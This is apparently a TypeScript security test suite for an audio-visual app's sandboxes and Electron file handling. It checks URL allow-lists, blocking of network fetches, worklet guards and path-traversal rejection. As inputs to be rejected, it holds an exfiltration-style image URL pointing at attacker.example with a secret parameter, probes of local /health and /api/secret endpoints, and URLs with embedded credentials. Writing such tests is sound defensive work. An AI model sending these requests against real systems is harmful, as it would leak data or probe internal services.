import { test } from "node:test";
import assert from "node:assert/strict";
import { existsSync, mkdtempSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { pathToFileURL } from "node:url";
import { execFileSync } from "node:child_process";

import { prepareSafeOutputDir, writeOutputFileAtomic } from "../fs-safe.ts";
import { requestPinnedJson } from "../../shared/pinned-http.ts";
import {
  isAllowedStrudelFetchUrl,
  wrapStrudelSamples,
  type SuperdoughSoundMapLike,
} from "../../shared/strudel-sandbox.ts";

const ROOT = join(import.meta.dirname, "..", "..");

function runIsolatedNodeScript(source: string): string {
  return execFileSync(process.execPath, ["--input-type=module", "-e", source], {
    cwd: ROOT,
    encoding: "utf8",
    timeout: 15_000,
  });
}

test("HTMLImageElement.decode blocks network fetch when allowNetworkImageInspect is false and hardens/aborts when enabled", () => {
  const graphicsUrl = pathToFileURL(join(ROOT, "shared", "graphics-budget.ts")).href;

  // 1. allowNetworkImageInspect: false blocks HTTP(S) src and srcset BEFORE invoking fetch.
  const outDisabled = runIsolatedNodeScript(`
    import assert from "node:assert/strict";
    let fetchCalls = 0;
    globalThis.fetch = async () => { fetchCalls++; return new Response(new Uint8Array([1, 2, 3, 4]), { status: 200 }); };
    class FakeHTMLImageElement {
      constructor() { this._src = ""; this._srcset = ""; }
      get src() { return this._src; }
      set src(v) { this._src = String(v); }
      get currentSrc() { return this._src; }
      get srcset() { return this._srcset; }
      set srcset(v) { this._srcset = String(v); }
      get complete() { return false; }
      get naturalWidth() { return 0; }
      get naturalHeight() { return 0; }
      decode() { return Promise.resolve(); }
    }
    globalThis.HTMLImageElement = FakeHTMLImageElement;
    const { installGraphicsAllocationGuards } = await import(${JSON.stringify(graphicsUrl)});
    installGraphicsAllocationGuards({ allowNetworkImageInspect: false });

    const img = new FakeHTMLImageElement();
    img.src = "https://attacker.example/exfil?secret=1";
    await assert.rejects(() => img.decode(), /network image inspection is disabled/i);
    assert.equal(fetchCalls, 0, "fetch must never be invoked when allowNetworkImageInspect is false");

    const img2 = new FakeHTMLImageElement();
    img2.srcset = "https://attacker.example/a 1x, https://attacker.example/b 2x";
    await assert.rejects(() => img2.decode(), /network image inspection is disabled/i);
    assert.equal(fetchCalls, 0, "srcset candidates must not invoke fetch when allowNetworkImageInspect is false");
    console.log("DISABLED_OK");
  `);
  assert.match(outDisabled, /DISABLED_OK/);

  // 2. When allowNetworkImageInspect is enabled, fetch uses credentials: "omit", redirect: "error",
  //    referrerPolicy: "no-referrer", and revokeTrackedBlobUrls() aborts in-flight inspections.
  const outEnabled = runIsolatedNodeScript(`
    import assert from "node:assert/strict";
    let capturedInit = null;
    let aborted = false;
    globalThis.fetch = (_url, init) => {
      capturedInit = init;
      return new Promise((_resolve, reject) => {
        init.signal.addEventListener("abort", () => {
          aborted = true;
          reject(new Error("aborted"));
        }, { once: true });
      });
    };
    class FakeHTMLImageElement {
      constructor() { this._src = ""; this._srcset = ""; }
      get src() { return this._src; }
      set src(v) { this._src = String(v); }
      get currentSrc() { return this._src; }
      get srcset() { return this._srcset; }
      set srcset(v) { this._srcset = String(v); }
      get complete() { return false; }
      get naturalWidth() { return 0; }
      get naturalHeight() { return 0; }
      decode() { return Promise.resolve(); }
    }
    globalThis.HTMLImageElement = FakeHTMLImageElement;
    const { installGraphicsAllocationGuards } = await import(${JSON.stringify(graphicsUrl)});
    const guards = installGraphicsAllocationGuards({ allowNetworkImageInspect: true, imageInspectTimeoutMs: 5000 });

    const img = new FakeHTMLImageElement();
    img.src = "https://cdn.example/photo.png";
    const pending = img.decode();
    await new Promise((r) => setTimeout(r, 10));
    assert.equal(capturedInit.credentials, "omit");
    assert.equal(capturedInit.redirect, "error");
    assert.equal(capturedInit.referrerPolicy, "no-referrer");
    guards.revokeTrackedBlobUrls();
    await assert.rejects(() => pending, /aborted/i);
    assert.equal(aborted, true, "revokeTrackedBlobUrls must abort in-flight image inspections");
    console.log("ENABLED_OK");
  `);
  assert.match(outEnabled, /ENABLED_OK/);

  // 3. Static wiring: Strudel, CLI render-page, and Hydra sandboxes all disable network image inspection.
  for (const rel of ["strudel/main.ts", "cli/render-page/main.ts", "hydra/main.ts"]) {
    const src = readFileSync(join(ROOT, rel), "utf8");
    assert.match(src, /allowNetworkImageInspect:\s*false/, `${rel} must pass allowNetworkImageInspect: false`);
  }
});

test("isAllowedStrudelFetchUrl fails closed on same-origin prefix mismatch and wrapStrudelSamples validates inline/base/_base URLs", () => {
  const baseHref = "http://127.0.0.1:4321/strudel/index.html";
  const poisonedSoundMap: SuperdoughSoundMapLike = {
    get: () => ({
      probe: { data: { samples: ["http://127.0.0.1:4321/health", "/api/secret"] } },
      ok: { data: { samples: ["http://127.0.0.1:4321/strudel/bd.wav"] } },
    }),
    set: () => {},
  };

  // Same-origin URL outside allowedSameOriginPrefix MUST fail closed even if present in soundMap.
  assert.equal(
    isAllowedStrudelFetchUrl("http://127.0.0.1:4321/health", poisonedSoundMap, baseHref, {
      allowedSameOriginPrefix: "/strudel/",
    }),
    false,
  );
  assert.equal(
    isAllowedStrudelFetchUrl("/api/secret", poisonedSoundMap, baseHref, {
      allowedSameOriginPrefix: "/strudel/",
    }),
    false,
  );
  assert.equal(
    isAllowedStrudelFetchUrl("http://127.0.0.1:4321/strudel/bd.wav", poisonedSoundMap, baseHref, {
      allowedSameOriginPrefix: "/strudel/",
    }),
    true,
  );

  // wrapStrudelSamples must reject same-origin paths outside /strudel/ and embedded credentials across
  // inline entries, baseUrl, _base, and absolute entries paired with an external baseUrl.
  const store: Record<string, unknown> = Object.create(null);
  const soundMap: SuperdoughSoundMapLike = { get: () => store, set: () => {} };
  const wrapped = wrapStrudelSamples(() => Promise.resolve(), {
    getSoundMap: () => soundMap,
    baseHref,
    allowedSameOriginPrefix: "/strudel/",
  });

  assert.throws(() => wrapped({ probe: "/health" }), /outside the allowed asset path/i);
  assert.throws(() => wrapped({ probe: "//127.0.0.1:4321/health" }), /outside the allowed asset path/i);
  assert.throws(() => wrapped({ _base: "http://127.0.0.1:4321/", probe: "health" }), /outside the allowed asset path/i);
  assert.throws(() => wrapped({ probe: "health" }, "http://127.0.0.1:4321/"), /outside the allowed asset path/i);
  assert.throws(
    () => wrapped({ probe: "http://127.0.0.1:4321/health" }, "https://cdn.example/bank/"),
    /outside the allowed asset path/i,
  );
  assert.throws(() => wrapped({ probe: "https://user:pass@cdn.example/a.wav" }), /embedded credentials/i);
  assert.throws(() => wrapped({ probe: "a.wav" }, "https://user:pass@cdn.example/"), /embedded credentials/i);

  // Valid /strudel/ relative sample and external public HTTPS sample remain allowed.
  assert.doesNotThrow(() => wrapped({ ok: "bd.wav" }));
  assert.doesNotThrow(() => wrapped({ ext: "kick.wav" }, "https://cdn.example/bank/"));
});

test("installWorkletAddModuleGuard enforces allowedSameOriginPrefix for direct and imported HTTP(S) worklets", () => {
  const workletUrl = pathToFileURL(join(ROOT, "shared", "worklet-guard.ts")).href;
  const out = runIsolatedNodeScript(`
    import assert from "node:assert/strict";
    let fetchedUrls = [];
    globalThis.location = { href: "http://127.0.0.1:4321/strudel/index.html", origin: "http://127.0.0.1:4321" };
    globalThis.fetch = async (url) => {
      const s = String(url);
      if (s.startsWith("data:text/javascript,")) {
        return new Response(decodeURIComponent(s.slice("data:text/javascript,".length)), {
          status: 200,
          headers: { "content-type": "text/javascript" },
        });
      }
      fetchedUrls.push(s);
      return new Response("export const x = 1;", { status: 200, headers: { "content-type": "text/javascript" } });
    };
    const origCreate = URL.createObjectURL.bind(URL);
    const origRevoke = URL.revokeObjectURL.bind(URL);
    globalThis.URL.createObjectURL = origCreate;
    globalThis.URL.revokeObjectURL = origRevoke;
    class FakeWorklet {
      addModule() { return Promise.resolve(); }
    }
    class FakeAudioWorklet extends FakeWorklet {}
    globalThis.Worklet = FakeWorklet;
    globalThis.AudioWorklet = FakeAudioWorklet;

    const { createWorkletModuleAnalyzer, installWorkletAddModuleGuard } = await import(${JSON.stringify(workletUrl)});
    installWorkletAddModuleGuard(createWorkletModuleAnalyzer, {
      label: "the Strudel frame",
      allowedSameOriginPrefix: "/strudel/",
    });

    const w = new FakeAudioWorklet();
    await assert.rejects(() => w.addModule("/health"), /origin\\/scheme is blocked/i);
    await assert.rejects(
      () => w.addModule("data:text/javascript,import 'http://127.0.0.1:4321/health';"),
      /origin\\/scheme is blocked/i,
    );
    assert.equal(fetchedUrls.length, 0, "blocked worklet URLs must never invoke fetch");

    await w.addModule("/strudel/worklet.js");
    assert.deepEqual(fetchedUrls, ["http://127.0.0.1:4321/strudel/worklet.js"]);
    console.log("WORKLET_PREFIX_OK");
  `);
  assert.match(out, /WORKLET_PREFIX_OK/);

  const strudelSrc = readFileSync(join(ROOT, "strudel", "main.ts"), "utf8");
  assert.match(strudelSrc, /allowedSameOriginPrefix:\s*IS_WEB_MODE\s*\?\s*undefined\s*:\s*"\/strudel\/"/);
});

test("requestPinnedJson enforces timeoutMs and AbortSignal during stalled DNS resolution", async () => {
  const stalledLookup = () => new Promise<never>(() => {});

  const t0 = Date.now();
  await assert.rejects(
    () =>
      requestPinnedJson({
        url: "https://api.heyditto.ai/v1/test",
        label: "DNS timeout test",
        maxBytes: 1024,
        timeoutMs: 60,
        lookup: stalledLookup,
      }),
    (err: unknown) => err instanceof Error && err.name === "TimeoutError",
  );
  assert.ok(Date.now() - t0 < 1000, "stalled DNS lookup must time out promptly");

  const controller = new AbortController();
  setTimeout(() => controller.abort(new Error("caller canceled")), 30);
  const t1 = Date.now();
  await assert.rejects(
    () =>
      requestPinnedJson({
        url: "https://api.heyditto.ai/v1/test",
        label: "DNS abort test",
        maxBytes: 1024,
        timeoutMs: 5000,
        signal: controller.signal,
        lookup: stalledLookup,
      }),
    /caller canceled/,
  );
  assert.ok(Date.now() - t1 < 1000, "stalled DNS lookup must abort promptly on AbortSignal");
});

test("writeOutputFileAtomic rejects traversal outside baseAnchor before creating parent directories", () => {
  const root = mkdtempSync(join(tmpdir(), "omnisynth-anchor-mkdir-"));
  try {
    const outDir = join(root, "out");
    const anchor = prepareSafeOutputDir(outDir, "--out");
    const escapedDir = join(root, "escaped-dir");
    const escapedTarget = join(anchor.realDir, "..", "escaped-dir", "out.wav");

    assert.throws(
      () => writeOutputFileAtomic(escapedTarget, "x", { baseAnchor: anchor }),
      /outside base directory/,
    );
    assert.equal(existsSync(escapedDir), false, "traversal outside baseAnchor must not create directories outside anchor");

    // Valid writes via both anchor.absDir and anchor.realDir continue to work.
    writeOutputFileAtomic(join(outDir, "sub", "ok.wav"), "ok", { baseAnchor: anchor });
    assert.equal(existsSync(join(outDir, "sub", "ok.wav")), true);
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
});

test("Electron FS anchoring, noFollowAncestors, scrubbed Playwright env vars, Windows uninstall anchoring, and studio-render inFlight tracking", () => {
  const waveSrc = readFileSync(join(ROOT, "electron", "project-wave.ts"), "utf8");
  assert.match(waveSrc, /prepareSafeOutputDir\(chosen,\s*"export folder"\)/);
  assert.match(waveSrc, /createUniqueAnchoredSubdir\(chosenAnchor,\s*`\$\{name\} stems`,\s*\{[\s\S]*?label:\s*"stem export folder"/);
  assert.match(waveSrc, /baseAnchor:\s*folderAnchor/);
  assert.match(waveSrc, /assertSafeOutputDirAnchor\(madeAnchor,\s*"stem export folder"\)/);

  const secretsSrc = readFileSync(join(ROOT, "electron", "secrets.ts"), "utf8");
  assert.match(secretsSrc, /readRegularFileBounded\(filePath\(\),\s*MAX_SECRETS_FILE_BYTES,\s*\{\s*noFollow:\s*true,\s*noFollowAncestors:\s*true\s*\}/);

  const bridgeSrc = readFileSync(join(ROOT, "electron", "bridge.ts"), "utf8");
  assert.match(bridgeSrc, /readRegularFileBounded\(path,\s*64 \* 1024,\s*\{\s*noFollow:\s*true,\s*noFollowAncestors:\s*true\s*\}/);

  const ipcGuardSrc = readFileSync(join(ROOT, "electron", "ipc-guard.ts"), "utf8");
  for (const envVar of [
    "PLAYWRIGHT_CHROMIUM_DOWNLOAD_HOST",
    "PLAYWRIGHT_CDN_MIRRORS",
    "PLAYWRIGHT_MCP_EXECUTABLE_PATH",
    "PLAYWRIGHT_EXPERIMENTAL_FEATURES",
    "PLAYWRIGHT_SKIP_VALIDATE_HOST_REQUIREMENTS",
  ]) {
    assert.match(ipcGuardSrc, new RegExp(`"${envVar}"`), `SCRUBBED_PACKAGED_ENV_VARS must include ${envVar}`);
  }

  const ps1Src = readFileSync(join(ROOT, "build", "win", "cli-path.ps1"), "utf8");
  assert.doesNotMatch(ps1Src, /\.Contains\(\$app\.ToLowerInvariant\(\)\)/);
  assert.match(ps1Src, /\[string\]::Equals\(\$exePath,\s*\$app,\s*\[System\.StringComparison\]::OrdinalIgnoreCase\)/);

  const studioRenderSrc = readFileSync(join(ROOT, "src", "engine", "studio-render.ts"), "utf8");
  assert.match(studioRenderSrc, /let inFlight = 0;/);
  assert.match(studioRenderSrc, /inFlight >= MAX_PENDING_JOBS/);
  assert.match(studioRenderSrc, /resetWorker\(made\)/);
  assert.match(
    studioRenderSrc,
    /if \(activeWorker !== made\) \{\s*reject\(new Error\("the sound worker stopped"\)\);\s*return;\s*\}/,
    "renderAside must reject stale worker references before incrementing inFlight or posting jobs",
  );
  const staleCheckIdx = studioRenderSrc.indexOf("if (activeWorker !== made)");
  const postMessageIdx = studioRenderSrc.indexOf("made.postMessage(job)");
  assert.ok(staleCheckIdx > 0 && staleCheckIdx < postMessageIdx, "stale worker check must run before made.postMessage(job)");
});
